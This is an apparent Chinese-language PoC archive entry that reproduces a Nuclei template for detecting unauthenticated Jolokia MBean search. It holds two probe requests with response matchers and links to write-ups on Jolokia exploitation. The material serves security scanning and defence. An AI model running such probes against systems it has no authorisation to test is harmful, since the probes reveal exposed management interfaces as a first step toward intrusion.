---
title: 'jolokia-mbean-search: Jolokia - Searching MBeans'
cve: ''
severity: 低危
type: ''
vendor: ''
product: Jolokia
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/jolokia/jolokia-mbean-search.yaml
biupoc_url: https://poc.biu.life/ti/eLeX29nKHvARuP5_WH1rNYMSFxwQK4msHHkXPsXXvJzPTCgwdwcA2xEwbhkh1UVOsiNeHNe46SMYOuKYST2t
references:
- https://jolokia.org/reference/html/manual/protocol/search.html
- https://jolokia.org/reference/html/manual/jolokia_mbeans.html
- https://jolokia.org/reference/html/manual/protocol/list.html
- https://dev.to/vishalendu/how-to-query-jmx-from-jolokia-rest-interface-39bg
- https://thinkloveshare.com/hacking/ssrf_to_rce_with_jolokia_and_mbeans/
- https://github.com/jolokia/jolokia/issues/615
- https://stackoverflow.com/questions/38838526/how-to-use-jolokia-to-retrieve-mbean-for-a-class
- https://jolokia.org/
- https://www.baeldung.com/jolokia-spring-boot-integration
- https://jolokia.org/reference/html/manual/protocol/read.html
---

# jolokia-mbean-search: Jolokia - Searching MBeans

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eLeX29nKHvARuP5_WH1rNYMSFxwQK4msHHkXPsXXvJzPTCgwdwcA2xEwbhkh1UVOsiNeHNe46SMYOuKYST2t) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：Jolokia
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Unauth users can search Mbeans in Jolokia.

## PoC

```yaml
id: jolokia-mbean-search

info:
  name: Jolokia - Searching MBeans
  author: pussycat0x
  severity: low
  description: Unauth users can search Mbeans in Jolokia.
  reference:
    - https://thinkloveshare.com/hacking/ssrf_to_rce_with_jolokia_and_mbeans/
    - https://github.com/laluka/jolokia-exploitation-toolkit
  metadata:
    max-request: 2
  tags: jolokia,springboot,mbean,tomcat,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/jolokia/search/*:test=test"
      - "{{BaseURL}}/actuator/jolokia/search/*:test=test"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: body
        words:
          - '"type":"search"'
          - '"value":'
        condition: and
# digest: 490a0046304402204d1f788d05d10175ffad1599819da4db8c3f3dc22bd319c92b2b1417f6a86e6b022017b29e7c682b9be6430d2562dc0e686d19d741db44fceedfaf8f9032acda82ff:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jolokia-mbean-search-jolokia-searching-mbeans.yaml`](../../pocs/2025/2025_jolokia-mbean-search-jolokia-searching-mbeans.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/jolokia/jolokia-mbean-search.yaml
- https://jolokia.org/reference/html/manual/protocol/search.html
- https://jolokia.org/reference/html/manual/jolokia_mbeans.html
- https://jolokia.org/reference/html/manual/protocol/list.html
- https://dev.to/vishalendu/how-to-query-jmx-from-jolokia-rest-interface-39bg
- https://thinkloveshare.com/hacking/ssrf_to_rce_with_jolokia_and_mbeans/
- https://github.com/jolokia/jolokia/issues/615
- https://stackoverflow.com/questions/38838526/how-to-use-jolokia-to-retrieve-mbean-for-a-class
- https://jolokia.org/
- https://www.baeldung.com/jolokia-spring-boot-integration
- https://jolokia.org/reference/html/manual/protocol/read.html
